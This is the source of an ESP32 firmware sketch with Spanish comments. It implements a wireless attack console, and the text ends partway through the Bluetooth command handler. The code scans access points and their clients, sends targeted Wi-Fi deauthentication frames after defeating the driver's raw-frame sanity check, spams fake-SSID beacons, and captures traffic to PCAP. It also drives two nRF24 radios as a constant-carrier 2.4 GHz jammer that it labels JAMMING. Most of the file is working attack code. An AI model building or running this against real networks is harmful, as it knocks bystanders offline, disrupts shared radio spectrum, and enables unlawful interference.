#include <WiFi.h>
#include "esp_wifi.h"
#include "esp_bt.h"
#include <FS.h>
#include <SPIFFS.h>
#include <SPI.h>
#include "RF24.h"
#include <Preferences.h>

// Pines soldados:
// HSPI (Mod1): CE=16, CSN=15, SCK=14, MOSI=13, MISO=12
// VSPI (Mod2): CE=22, CSN=21, SCK=18, MOSI=23, MISO=19

enum MainMenuMode {
  MAIN_MENU_SELECT = 0,
  MAIN_WIFI = 1,
  MAIN_BT = 2,
  MAIN_MODE_SELECT = 3
};

// --- Modo de consola (que sistema "carga" los menus) ---
// Se guarda en NVS (Preferences) para que, una vez elegido, persista entre
// reinicios SIN volver a preguntar. Se puede recambiar en caliente con el
// comando 'modo' (desde el menu principal, WIFI o BT), sin reflashear.
Preferences prefs;
bool scriptMode = false;      // true = Script Python manda los menus; false = consola nativa del ESP32
bool modeConfigured = false;  // true si ya hay una preferencia guardada en NVS

struct ClientEntry {
  uint8_t mac[6];
  int8_t rssi;
  uint32_t lastSeen;
};

static const int MAX_CLIENTS = 20;
ClientEntry clients[MAX_CLIENTS];
int clientCount = 0;

MainMenuMode currentMainMode = MAIN_MENU_SELECT;

uint8_t targetBssid[6] = { 0 };
bool hasTargetBssid = false;
uint8_t targetChannel = 1;
int selectedClientIdx = -1;
char currentSsid[33] = "";

bool autoScanRunning = false;
uint32_t lastAutoScanMs = 0;
const uint32_t AUTO_SCAN_INTERVAL_MS = 4000;

// --- Refresco automatico de listado de clientes (mismo patron que autoScanRunning) ---
bool autoListRunning = false;
uint32_t lastAutoListMs = 0;
const uint32_t AUTO_LIST_INTERVAL_MS = 2000;  // refresco cada 2s

// --- Baud alternante durante el selector de modo de consola ---
// Mientras currentMainMode == MAIN_MODE_SELECT y nadie respondio todavia,
// no se sabe de antemano en que baud esta escuchando quien se conecto: un
// monitor serie generico suele abrir a 115200, mientras que
// Bluefi_console.py SIEMPRE abre a 921600 (BAUD fijo en el script). Para
// que cualquiera de los dos pueda leer la pregunta sin adivinar, el ESP32
// alterna la UART cada BAUD_ALT_INTERVAL_MS, reimprimiendo la pregunta en
// cada cambio. Apenas se elige una opcion, el baud queda FIJO en el que
// corresponde (115200 nativo/CLI/web, 921600 script) y la alternancia para.
uint32_t currentBaud = 921600;  // debe coincidir con el Serial.begin() de setup()
uint32_t lastBaudSwitchMs = 0;
const uint32_t BAUD_ALT_INTERVAL_MS = 5000;  // 5s por ventana

bool deauthRunning = false;
uint32_t lastDeauthMs = 0;
uint32_t deauthIntervalMs = 80;  // Intervalo seguro para evitar saturar cola TX (257)
uint32_t sentFrames = 0;
uint32_t maxBurstFrames = 200;  // Rafaga acotada por defecto (0 = continuo hasta 'stop')

// --- Beacon Spam ---
bool beaconSpamRunning = false;
uint32_t lastBeaconMs = 0;
uint32_t beaconIntervalMs = 100;
uint32_t beaconSentCount = 0;
int beaconSsidIdx = 0;
uint8_t beaconFakeMac[6];

const char *beaconSsidList[] = {
  "Lab_Red_Fantasma_01",
  "Lab_Red_Fantasma_02",
  "Lab_Red_Fantasma_03",
  "Lab_Red_Fantasma_04",
  "Lab_Red_Fantasma_05"
};
const int BEACON_SSID_COUNT = sizeof(beaconSsidList) / sizeof(beaconSsidList[0]);

bool wifiSniffPrint = false;
bool wifiPcapRecording = false;
uint32_t wifiPacketCounter = 0;
fs::File wifiPcapFile;

SPIClass *spiHSPI = nullptr;
RF24 radioHSPI(16, 15, 16000000);
RF24 radioVSPI(22, 21, 16000000);
bool radiosInitialized = false;

byte btChannel = 45;
unsigned int btSweepFlag = 0;
bool btJammingActive = false;
int btMode = 2;  // 1 = barrido 0..14, 2 = barrido 2..79 (paso 2)

extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg1, int32_t arg2, int32_t arg3) {
  return 0;
}

void formatMac(const uint8_t m[6], char *buf, size_t len) {
  snprintf(buf, len, "%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]);
}

bool macEquals(const uint8_t *a, const uint8_t *b) {
  for (int i = 0; i < 6; i++) {
    if (a[i] != b[i]) return false;
  }
  return true;
}

void recordClient(const uint8_t *mac, int8_t rssi) {
  for (int i = 0; i < clientCount; i++) {
    if (macEquals(clients[i].mac, mac)) {
      clients[i].rssi = rssi;
      clients[i].lastSeen = millis();
      return;
    }
  }
  if (clientCount < MAX_CLIENTS) {
    memcpy(clients[clientCount].mac, mac, 6);
    clients[clientCount].rssi = rssi;
    clients[clientCount].lastSeen = millis();
    clientCount++;
  }
}

void writePcapGlobalHeader(fs::File &f) {
  uint32_t magic = 0xa1b2c3d4;
  uint16_t version_major = 2;
  uint16_t version_minor = 4;
  int32_t thiszone = 0;
  uint32_t sigfigs = 0;
  uint32_t snaplen = 2500;
  uint32_t network = 105;

  f.write((uint8_t *)&magic, 4);
  f.write((uint8_t *)&version_major, 2);
  f.write((uint8_t *)&version_minor, 2);
  f.write((uint8_t *)&thiszone, 4);
  f.write((uint8_t *)&sigfigs, 4);
  f.write((uint8_t *)&snaplen, 4);
  f.write((uint8_t *)&network, 4);
}

void writePcapPacketHeader(fs::File &f, uint32_t len) {
  uint32_t now = millis();
  uint32_t ts_sec = now / 1000;
  uint32_t ts_usec = (now % 1000) * 1000;
  uint32_t incl_len = len;
  uint32_t orig_len = len;

  f.write((uint8_t *)&ts_sec, 4);
  f.write((uint8_t *)&ts_usec, 4);
  f.write((uint8_t *)&incl_len, 4);
  f.write((uint8_t *)&orig_len, 4);
}

void snifferCb(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (currentMainMode != MAIN_WIFI || deauthRunning) return;
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  uint32_t len = pkt->rx_ctrl.sig_len;
  if (len < 24 || len > 2500) return;

  wifiPacketCounter++;

  if (wifiPcapRecording && wifiPcapFile) {
    bool relevant = true;
    if (hasTargetBssid) {
      const uint8_t *hdr = pkt->payload;
      const uint8_t *addr1 = &hdr[4];
      const uint8_t *addr2 = &hdr[10];
      const uint8_t *addr3 = &hdr[16];
      relevant = macEquals(addr1, targetBssid) || macEquals(addr2, targetBssid) || macEquals(addr3, targetBssid);
    }
    if (relevant) {
      writePcapPacketHeader(wifiPcapFile, len);
      wifiPcapFile.write(pkt->payload, len);
    }
  }

  if (hasTargetBssid) {
    const uint8_t *hdr = pkt->payload;
    const uint8_t *addr1 = &hdr[4];
    const uint8_t *addr2 = &hdr[10];
    const uint8_t *addr3 = &hdr[16];

    if (macEquals(addr2, targetBssid) && !(addr1[0] & 0x01) && !macEquals(addr1, targetBssid)) {
      recordClient(addr1, pkt->rx_ctrl.rssi);
    } else if (macEquals(addr1, targetBssid) && !(addr2[0] & 0x01) && !macEquals(addr2, targetBssid)) {
      recordClient(addr2, pkt->rx_ctrl.rssi);
    } else if (macEquals(addr3, targetBssid) && !(addr2[0] & 0x01) && !macEquals(addr2, targetBssid)) {
      recordClient(addr2, pkt->rx_ctrl.rssi);
    }
  }

  if (wifiSniffPrint && (wifiPacketCounter % 15 == 0)) {
    uint8_t fc = pkt->payload[0];
    uint8_t ftype = (fc >> 2) & 0x03;
    uint8_t fsubtype = (fc >> 4) & 0x0F;
    Serial.printf("[PKT #%lu] CH:%u Tipo:%u Subtipo:%u RSSI:%d Len:%lu\n",
                  (unsigned long)wifiPacketCounter, targetChannel, ftype, fsubtype,
                  (int)pkt->rx_ctrl.rssi, (unsigned long)len);
  }
}

void buildDeauthFrame(uint8_t *frame, const uint8_t *dst, const uint8_t *src, const uint8_t *bssid, uint16_t reason = 7) {
  frame[0] = 0xC0;  // Deauthentication
  frame[1] = 0x00;
  frame[2] = 0x3A;
  frame[3] = 0x01;
  memcpy(&frame[4], dst, 6);
  memcpy(&frame[10], src, 6);
  memcpy(&frame[16], bssid, 6);
  frame[22] = 0x00;
  frame[23] = 0x00;
  frame[24] = (uint8_t)(reason & 0xFF);
  frame[25] = (uint8_t)((reason >> 8) & 0xFF);
}

int buildBeaconFrame(uint8_t *frame, const uint8_t *srcMac, const char *ssid, uint8_t channel) {
  int pos = 0;
  frame[pos++] = 0x80;
  frame[pos++] = 0x00;  // Frame control: Beacon
  frame[pos++] = 0x00;
  frame[pos++] = 0x00;  // Duration

  memset(&frame[pos], 0xFF, 6);
  pos += 6;  // Destino: broadcast
  memcpy(&frame[pos], srcMac, 6);
  pos += 6;  // Source
  memcpy(&frame[pos], srcMac, 6);
  pos += 6;  // BSSID

  frame[pos++] = 0x00;
  frame[pos++] = 0x00;  // Seq/frag

  memset(&frame[pos], 0x00, 8);
  pos += 8;  // Timestamp
  frame[pos++] = 0x64;
  frame[pos++] = 0x00;  // Beacon interval (100 TU)
  frame[pos++] = 0x01;
  frame[pos++] = 0x00;  // Capability (ESS, open)

  uint8_t ssidLen = strlen(ssid);
  if (ssidLen > 32) ssidLen = 32;
  frame[pos++] = 0x00;
  frame[pos++] = ssidLen;  // Tag: SSID
  memcpy(&frame[pos], ssid, ssidLen);
  pos += ssidLen;

  uint8_t rates[8] = { 0x82, 0x84, 0x8B, 0x96, 0x24, 0x30, 0x48, 0x6C };
  frame[pos++] = 0x01;
  frame[pos++] = 0x08;  // Tag: Supported rates
  memcpy(&frame[pos], rates, 8);
  pos += 8;

  frame[pos++] = 0x03;
  frame[pos++] = 0x01;  // Tag: DS Parameter set
  frame[pos++] = channel;

  return pos;
}

void stopDeauth() {
  if (!deauthRunning) return;
  deauthRunning = false;
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_STA);
  if (hasTargetBssid) {
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&snifferCb);
    esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
  }
  Serial.printf("[DEAUTH OFF] Detenido. Tramas enviadas: %lu\n", (unsigned long)sentFrames);
}

void startDeauth(uint32_t frameLimit) {
  if (!hasTargetBssid) {
    Serial.println("[AVISO] Primero selecciona una red con 'red <n>'.");
    return;
  }
  if (selectedClientIdx < 0 || selectedClientIdx >= clientCount) {
    Serial.println("[AVISO] Primero selecciona un cliente con 'sel <n>'.");
    return;
  }

  autoScanRunning = false;
  stopBeaconSpam();
  maxBurstFrames = frameLimit;
  sentFrames = 0;
  lastDeauthMs = millis() - deauthIntervalMs;

  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP("ESP32_LAB_AP", nullptr, targetChannel, true);
  esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
  deauthRunning = true;

  char bssidStr[18], cliStr[18];
  formatMac(targetBssid, bssidStr, sizeof(bssidStr));
  formatMac(clients[selectedClientIdx].mac, cliStr, sizeof(cliStr));
  Serial.printf("[DEAUTH ON] AP: %s | Cliente: %s | CH: %u | Limite: %lu | Intervalo: %lu ms\n",
                bssidStr, cliStr, targetChannel,
                (unsigned long)maxBurstFrames, (unsigned long)deauthIntervalMs);
}

void sendOneDeauthStep() {
  const uint8_t *cliMac = clients[selectedClientIdx].mac;
  uint8_t pktApToCli[26];
  uint8_t pktCliToAp[26];

  buildDeauthFrame(pktApToCli, cliMac, targetBssid, targetBssid, 7);
  buildDeauthFrame(pktCliToAp, targetBssid, cliMac, targetBssid, 7);

  esp_err_t e1 = esp_wifi_80211_tx(WIFI_IF_AP, pktApToCli, sizeof(pktApToCli), false);
  if (e1 != ESP_OK) {
    Serial.printf("[ERROR] TX AP->CLI (%d) tras %lu tramas\n", (int)e1, (unsigned long)sentFrames);
    stopDeauth();
    return;
  }
  sentFrames++;
  delay(2);
  taskYIELD();

  if (maxBurstFrames == 0 || sentFrames < maxBurstFrames) {
    esp_err_t e2 = esp_wifi_80211_tx(WIFI_IF_AP, pktCliToAp, sizeof(pktCliToAp), false);
    if (e2 != ESP_OK) {
      Serial.printf("[ERROR] TX CLI->AP (%d) tras %lu tramas\n", (int)e2, (unsigned long)sentFrames);
      stopDeauth();
      return;
    }
    sentFrames++;
    delay(2);
    taskYIELD();
  }

  if (sentFrames % 50 == 0) {
    Serial.printf("[TX] Tramas enviadas: %lu\n", (unsigned long)sentFrames);
  }

  if (maxBurstFrames > 0 && sentFrames >= maxBurstFrames) {
    Serial.println("[RAFAGA COMPLETA]");
    stopDeauth();
  }
}

void stopBeaconSpam() {
  if (!beaconSpamRunning) return;
  beaconSpamRunning = false;
  WiFi.softAPdisconnect(true);
  WiFi.mode(WIFI_STA);
  if (hasTargetBssid) {
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&snifferCb);
    esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
  }
  Serial.printf("[BEACON SPAM OFF] Detenido. Tramas enviadas: %lu\n", (unsigned long)beaconSentCount);
}

void startBeaconSpam() {
  autoScanRunning = false;
  autoListRunning = false;
  stopDeauth();
  beaconSentCount = 0;
  beaconSsidIdx = 0;
  lastBeaconMs = millis() - beaconIntervalMs;

  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP("ESP32_LAB_AP_BEACON", nullptr, targetChannel, true);
  esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
  beaconSpamRunning = true;

  Serial.printf("[BEACON SPAM ON] CH:%u | Intervalo: %lu ms | SSIDs simulados: %d\n",
                targetChannel, (unsigned long)beaconIntervalMs, BEACON_SSID_COUNT);
}

void sendOneBeaconStep() {
  uint8_t frame[128];
  beaconFakeMac[0] = 0x02;  // bit locally-administered
  for (int i = 1; i < 6; i++) beaconFakeMac[i] = random(0, 256);

  const char *ssid = beaconSsidList[beaconSsidIdx];
  int len = buildBeaconFrame(frame, beaconFakeMac, ssid, targetChannel);

  esp_err_t e = esp_wifi_80211_tx(WIFI_IF_AP, frame, len, false);
  if (e != ESP_OK) {
    Serial.printf("[ERROR] TX Beacon (%d) tras %lu tramas\n", (int)e, (unsigned long)beaconSentCount);
    stopBeaconSpam();
    return;
  }
  beaconSentCount++;
  beaconSsidIdx = (beaconSsidIdx + 1) % BEACON_SSID_COUNT;

  if (beaconSentCount % 50 == 0) {
    Serial.printf("[BEACON TX] Tramas enviadas: %lu\n", (unsigned long)beaconSentCount);
  }
}

void scanNetworks() {
  stopDeauth();
  stopBeaconSpam();
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_STA);
  WiFi.disconnect(true);
  delay(50);

  int n = WiFi.scanNetworks(false, true);
  Serial.printf("\n[SCAN] Redes encontradas: %d\n", n);
  if (n > 0) {
    for (int i = 0; i < n; i++) {
      Serial.printf("  [%d] SSID: %s | BSSID: %s | CH: %d | RSSI: %d dBm\n",
                    i, WiFi.SSID(i).c_str(), WiFi.BSSIDstr(i).c_str(),
                    WiFi.channel(i), WiFi.RSSI(i));
    }
  }
  Serial.println("Usa 'red <indice>' para fijar red y ver clientes ('stop' pausa el refresco).");
  lastAutoScanMs = millis();
}

void stepAutoScan() {
  if (currentMainMode != MAIN_WIFI || !autoScanRunning || deauthRunning || wifiPcapRecording) {
    return;
  }
  if (millis() - lastAutoScanMs >= AUTO_SCAN_INTERVAL_MS) {
    lastAutoScanMs = millis();
    scanNetworks();
  }
}

void selectNetwork(int idx) {
  autoScanRunning = false;
  stopDeauth();
  stopBeaconSpam();
  int n = WiFi.scanComplete();
  if (n <= 0) n = WiFi.scanNetworks(false, true);
  if (idx < 0 || idx >= n) {
    Serial.println("[AVISO] Indice de red invalido.");
    return;
  }
  memcpy(targetBssid, WiFi.BSSID(idx), 6);
  hasTargetBssid = true;
  targetChannel = (uint8_t)WiFi.channel(idx);
  clientCount = 0;
  selectedClientIdx = -1;
  strncpy(currentSsid, WiFi.SSID(idx).c_str(), sizeof(currentSsid) - 1);
  currentSsid[sizeof(currentSsid) - 1] = '\0';

  char bssidStr[18];
  formatMac(targetBssid, bssidStr, sizeof(bssidStr));
  Serial.printf("[OBJETIVO] SSID: %s | BSSID: %s | CH: %u\n",
                WiFi.SSID(idx).c_str(), bssidStr, targetChannel);

  esp_wifi_set_promiscuous(true);
  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
}

void printClients() {
  char macStr[18];
  Serial.println("\n[CLIENTES DETECTADOS]");
  if (clientCount == 0) {
    Serial.println("  (Sin clientes registrados aun; genera trafico en el equipo)");
    return;
  }
  for (int i = 0; i < clientCount; i++) {
    formatMac(clients[i].mac, macStr, sizeof(macStr));
    const char *mark = (i == selectedClientIdx) ? " <-- SELECCIONADO" : "";
    Serial.printf("  %d) MAC: %s | RSSI: %d dBm | Visto hace %lu ms%s\n",
                  i + 1, macStr, clients[i].rssi,
                  (unsigned long)(millis() - clients[i].lastSeen), mark);
  }
}

void stepAutoList() {
  if (currentMainMode != MAIN_WIFI || !autoListRunning || deauthRunning) {
    return;
  }
  if (millis() - lastAutoListMs >= AUTO_LIST_INTERVAL_MS) {
    lastAutoListMs = millis();
    printClients();
  }
}

void printWifiStatusLine() {
  char bssidStr[18] = "--";
  if (hasTargetBssid) formatMac(targetBssid, bssidStr, sizeof(bssidStr));

  char cliStr[18] = "--";
  if (selectedClientIdx >= 0 && selectedClientIdx < clientCount) {
    formatMac(clients[selectedClientIdx].mac, cliStr, sizeof(cliStr));
  }

  const char *activeStr = "ninguno";
  if (deauthRunning) activeStr = "DEAUTH";
  else if (beaconSpamRunning) activeStr = "BEACON SPAM";
  else if (autoScanRunning) activeStr = "SCAN (auto)";
  else if (autoListRunning) activeStr = "LIST (auto)";
  else if (wifiPcapRecording) activeStr = "PCAP";
  else if (wifiSniffPrint) activeStr = "SNIFF";

  Serial.printf("[ESTADO] Red: %s (%s) CH:%u | Cliente: %s | Activo: %s\n",
                hasTargetBssid ? currentSsid : "--",
                bssidStr, targetChannel, cliStr, activeStr);
}

void toggleWifiPcap() {
  if (!wifiPcapRecording) {
    autoScanRunning = false;
    autoListRunning = false;
    if (!SPIFFS.begin(true)) {
      Serial.println("[ERROR] No se pudo montar SPIFFS.");
      return;
    }
    wifiPcapFile = SPIFFS.open("/capture.pcap", FILE_WRITE);
    if (!wifiPcapFile) {
      Serial.println("[ERROR] No se pudo crear /capture.pcap.");
      return;
    }
    writePcapGlobalHeader(wifiPcapFile);
    wifiPcapRecording = true;
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&snifferCb);
    esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
    Serial.println("[PCAP] Grabando en /capture.pcap (envia 'pcap' de nuevo para cerrar).");
    if (hasTargetBssid) {
      Serial.println("[PCAP] Filtro activo: solo se grabara trafico del BSSID objetivo.");
    } else {
      Serial.println("[AVISO] No hay red seleccionada: se grabara todo el trafico del canal (sin filtrar).");
    }
  } else {
    wifiPcapRecording = false;
    if (wifiPcapFile) {
      wifiPcapFile.flush();
      wifiPcapFile.close();
    }
    Serial.printf("[PCAP] Guardado /capture.pcap (%lu paquetes vistos en total).\n",
                  (unsigned long)wifiPacketCounter);
  }
}

void dumpWifiPcapHex() {
  if (wifiPcapRecording) {
    Serial.println("[AVISO] Deten primero la grabacion con 'pcap'.");
    return;
  }
  if (!SPIFFS.begin(false) || !SPIFFS.exists("/capture.pcap")) {
    Serial.println("[ERROR] No existe /capture.pcap en SPIFFS.");
    return;
  }
  fs::File f = SPIFFS.open("/capture.pcap", FILE_READ);
  if (!f) {
    Serial.println("[ERROR] No se pudo abrir /capture.pcap.");
    return;
  }
  Serial.printf("--- INICIO PCAP (%u bytes) ---\n", (unsigned int)f.size());
  size_t i = 0;
  while (f.available()) {
    uint8_t b = f.read();
    Serial.printf("%02X", b);
    i++;
    if (i % 32 == 0) Serial.println();
  }
  if (i % 32 != 0) Serial.println();
  Serial.println("--- FIN PCAP ---");
  f.close();
}

void stopAllWifi() {
  autoScanRunning = false;
  autoListRunning = false;
  stopDeauth();
  stopBeaconSpam();
  wifiSniffPrint = false;
  if (wifiPcapRecording) {
    toggleWifiPcap();
  }
  WiFi.scanDelete();
  esp_wifi_set_promiscuous(false);
  WiFi.softAPdisconnect(true);
  WiFi.disconnect(true);
  WiFi.mode(WIFI_OFF);
}

void printWifiMenu() {
  Serial.println("\n================ MENU WIFI LAB ================");
  Serial.println(" [RECONOCIMIENTO]");
  Serial.println("  scan          -> Escanear y refrescar redes cada 4s");
  Serial.println("  red <n>       -> Seleccionar red por indice");
  Serial.println("  list          -> Listar clientes (refresco automatico cada 2s)");
  Serial.println("  sel <n>       -> Seleccionar cliente por indice");
  Serial.println();
  Serial.println(" [ATAQUES]  (requieren red + cliente seleccionados)");
  Serial.println("  burst [n]     -> Rafaga deauth acotada (defecto 200 tramas)");
  Serial.println("  start         -> Deauth continuo hasta 'stop'");
  Serial.println("  beacon        -> Beacon Spam (SSIDs falsos) hasta 'stop'");
  Serial.println("  stop          -> Detener deauth/beacon/refresco de scan o list");
  Serial.println("  ms <80..1000> -> Intervalo TX en ms (defecto 80)");
  Serial.println("  ch <1..13>    -> Fijar canal manualmente");
  Serial.println();
  Serial.println(" [CAPTURA]");
  Serial.println("  sniff         -> Alternar log de paquetes en consola");
  Serial.println("  pcap          -> Iniciar/detener captura /capture.pcap (filtrada por red objetivo)");
  Serial.println("  hex           -> Volcar /capture.pcap en HEX");
  Serial.println();
  Serial.println(" [SISTEMA]");
  Serial.println("  menu          -> Mostrar este menu");
  Serial.println("  modo          -> Cambiar modo de consola (Script / ESP32 nativo)");
  Serial.println("  z             -> Volver al menu principal (BT / WIFI)");
  Serial.println("================================================");
}

void handleWifiCommand(String cmd) {
  cmd.trim();
  if (cmd.length() == 0) return;
  String low = cmd;
  low.toLowerCase();

  if (low == "modo") {
    stopAllWifi();
    Serial.println("\n>>> SALIENDO DE WIFI PARA CAMBIAR MODO DE CONSOLA <<<");
    promptConsoleMode();
    return;
  }

  if (low == "z") {
    stopAllWifi();
    currentMainMode = MAIN_MENU_SELECT;
    Serial.println("\n>>> REGRESANDO AL MENU PRINCIPAL <<<");
    Serial.println("Selecciona 'w' para WIFI o 'b' para BT.");
  } else if (low == "scan") {
    autoScanRunning = true;
    scanNetworks();
  } else if (low.startsWith("red ")) {
    selectNetwork(low.substring(4).toInt());
  } else if (low == "list") {
    autoListRunning = true;
    lastAutoListMs = millis();
    printClients();
  } else if (low.startsWith("sel ")) {
    int idx = low.substring(4).toInt() - 1;
    if (idx >= 0 && idx < clientCount) {
      selectedClientIdx = idx;
      char macStr[18];
      formatMac(clients[idx].mac, macStr, sizeof(macStr));
      Serial.printf("[SELECCIONADO] #%d -> %s (RSSI: %d dBm)\n",
                    idx + 1, macStr, clients[idx].rssi);
    } else {
      Serial.println("[AVISO] Indice fuera de rango. Usa 'list' primero.");
    }
  } else if (low == "burst" || low.startsWith("burst ")) {
    uint32_t count = 200;
    if (low.length() > 5) {
      String arg = low.substring(5);
      arg.trim();
      long parsed = arg.toInt();
      if (parsed > 0) {
        count = (uint32_t)parsed;
      } else {
        Serial.println("[AVISO] Cantidad invalida. Usa 'burst' o 'burst <n>'.");
        return;
      }
    }
    startDeauth(count);
  } else if (low == "start") {
    startDeauth(0);
  } else if (low == "beacon") {
    startBeaconSpam();
  } else if (low == "stop") {
    if (deauthRunning) {
      stopDeauth();
    } else if (beaconSpamRunning) {
      stopBeaconSpam();
    } else if (autoScanRunning) {
      autoScanRunning = false;
      Serial.println("[SCAN AUTO OFF] Refresco automatico de redes pausado.");
    } else if (autoListRunning) {
      autoListRunning = false;
      Serial.println("[LIST AUTO OFF] Refresco automatico de clientes pausado.");
    } else {
      Serial.println("[INFO] Nada activo para detener.");
    }
  } else if (low.startsWith("ms ")) {
    int val = low.substring(3).toInt();
    if (val >= 80 && val <= 1000) {
      deauthIntervalMs = (uint32_t)val;
      Serial.printf("[INTERVALO] %lu ms\n", (unsigned long)deauthIntervalMs);
    } else {
      Serial.println("[AVISO] Usa un valor entre 80 y 1000 ms para evitar error 257.");
    }
  } else if (low.startsWith("ch ")) {
    int ch = low.substring(3).toInt();
    if (ch >= 1 && ch <= 13) {
      targetChannel = (uint8_t)ch;
      esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
      Serial.printf("[CANAL] Fijado en CH:%u\n", targetChannel);
    } else {
      Serial.println("[AVISO] Canal fuera de rango (1-13).");
    }
  } else if (low == "sniff") {
    wifiSniffPrint = !wifiSniffPrint;
    if (wifiSniffPrint) {
      autoScanRunning = false;
      esp_wifi_set_promiscuous(true);
      esp_wifi_set_promiscuous_rx_cb(&snifferCb);
      esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
    }
    Serial.printf("[SNIFFER LOG] %s\n", wifiSniffPrint ? "ON" : "OFF");
  } else if (low == "pcap") {
    toggleWifiPcap();
  } else if (low == "hex") {
    dumpWifiPcapHex();
  } else if (low == "menu" || low == "m") {
    printWifiMenu();
  } else {
    Serial.println("Comandos: 'scan', 'red <n>', 'list', 'sel <n>', 'burst [n]', 'start', 'beacon', 'stop', 'ms <80..1000>', 'ch <1..13>', 'sniff', 'pcap', 'hex', 'z'");
  }

  if (currentMainMode == MAIN_WIFI) {
    printWifiStatusLine();
  }
}

bool configRadio(RF24 &radio, SPIClass *bus, const char *nombre, bool quiet = false) {
  if (!radio.begin(bus)) {
    if (!quiet) {
      Serial.print("[ERROR] ");
      Serial.print(nombre);
      Serial.println(" no inicio.");
    }
    return false;
  }
  if (!quiet) {
    Serial.print("[OK] ");
    Serial.print(nombre);
    Serial.println(" listo.");
  }
  radio.setAutoAck(false);
  radio.stopListening();
  radio.setRetries(0, 0);
  radio.setPayloadSize(5);
  radio.setAddressWidth(3);
  radio.setPALevel(RF24_PA_MAX, true);
  radio.setDataRate(RF24_2MBPS);
  radio.setCRCLength(RF24_CRC_DISABLED);
  return true;
}

void initRadiosOnce() {
  if (radiosInitialized) return;
  spiHSPI = new SPIClass(HSPI);
  spiHSPI->begin(14, 12, 13, 15);
  SPI.begin(18, 19, 23, 21);

  delay(200);
  configRadio(radioHSPI, spiHSPI, "HSPI (Mod1)");
  delay(200);
  configRadio(radioVSPI, &SPI, "VSPI (Mod2)");
  radiosInitialized = true;
}

void setBothBtChannels(byte ch) {
  btChannel = ch;
  if (radiosInitialized) {
    radioHSPI.setChannel(btChannel);
    radioVSPI.setChannel(btChannel);
  }
}

void stopAllBt() {
  btJammingActive = false;
  if (radiosInitialized) {
    radioHSPI.stopConstCarrier();
    radioVSPI.stopConstCarrier();
    delay(200);
    configRadio(radioHSPI, spiHSPI, "HSPI (Mod1)", true);
    delay(200);
    configRadio(radioVSPI, &SPI, "VSPI (Mod2)", true);
  }
}

void stepBtModeTwo() {
  if (btSweepFlag == 0) {
    if (btChannel + 2 <= 79) {
      btChannel += 2;
    } else {
      btSweepFlag = 1;
      btChannel -= 2;
    }
  } else {
    if (btChannel >= 4) {
      btChannel -= 2;
    } else {
      btSweepFlag = 0;
      btChannel += 2;
    }
  }
  setBothBtChannels(btChannel);
}

void stepBtModeOne() {
  static byte chOne = 0;
  setBothBtChannels(chOne);
  chOne++;
  if (chOne >= 15) {
    chOne = 0;
  }
}

void printBtMenu() {
  Serial.println();
  Serial.println("=== MENU CONTROL 2.4GHz / BT ===");
  Serial.println("  [1] Iniciar barrido MODO 1 (canales 0-14)");
  Serial.println("  [2] Iniciar barrido MODO 2 (canales 2-79, salto 2)");
  Serial.println("  [s] DETENER transmision (OFF)");
  Serial.println("  [e] Ver ESTADO actual");
  Serial.println("  [r] Verificar tarjetas nRF24 (HSPI / VSPI)");
  Serial.println("  [z] Volver al menu principal (BT / WIFI)");
  Serial.println("  [m] Mostrar este menu");
  Serial.println("  modo (palabra completa) -> Cambiar modo de consola (Script / ESP32 nativo)");
  Serial.println("==================================");
}

void printBtStatus() {
  Serial.print("[ESTADO] Transmision BT/2.4GHz: ");
  Serial.println(btJammingActive ? "ACTIVA (JAMMING ON)" : "DETENIDA (IDLE / OFF)");
  Serial.print("[ESTADO] Modo seleccionado: ");
  Serial.println(btMode == 1 ? "MODO 1 (0-14)" : "MODO 2 (2-79)");
  Serial.print("[ESTADO] Canal actual: ");
  Serial.println(btChannel);
}

void printRadioStatus() {
  Serial.println("\n[ESTADO TARJETAS nRF24]");
  if (!radiosInitialized) {
    Serial.println("  Aviso: las radios aun no se han inicializado en esta sesion.");
    Serial.println("  Sal con 'z' y vuelve a entrar con 'b' para forzar la init.");
    return;
  }
  bool hspiOk = radioHSPI.isChipConnected();
  bool vspiOk = radioVSPI.isChipConnected();
  Serial.printf("  HSPI (Mod1) -> %s\n", hspiOk ? "OK (detectada y responde)" : "NO DETECTADA (revisar cableado/soldadura)");
  Serial.printf("  VSPI (Mod2) -> %s\n", vspiOk ? "OK (detectada y responde)" : "NO DETECTADA (revisar cableado/soldadura)");
}

void processBtLine(String line) {
  line.trim();
  if (line.length() == 0) return;

  String lowFull = line;
  lowFull.toLowerCase();
  if (lowFull == "modo") {
    stopAllBt();
    Serial.println("\n>>> SALIENDO DE BT PARA CAMBIAR MODO DE CONSOLA <<<");
    promptConsoleMode();
    return;
  }

  for (size_t i = 0; i < line.length(); i++) {
    char cmd = line.charAt(i);
    switch (cmd) {
      case 'z':
      case 'Z':
        stopAllBt();
        currentMainMode = MAIN_MENU_SELECT;
        Serial.println("\n>>> REGRESANDO AL MENU PRINCIPAL <<<");
        Serial.println("Selecciona 'w' para WIFI o 'b' para BT.");
        return;
      case '1':
        if (btJammingActive) {
          stopAllBt();
        }
        btMode = 1;
        btJammingActive = true;
        if (radiosInitialized) {
          radioHSPI.startConstCarrier(RF24_PA_MAX, btChannel);
          radioVSPI.startConstCarrier(RF24_PA_MAX, btChannel);
        }
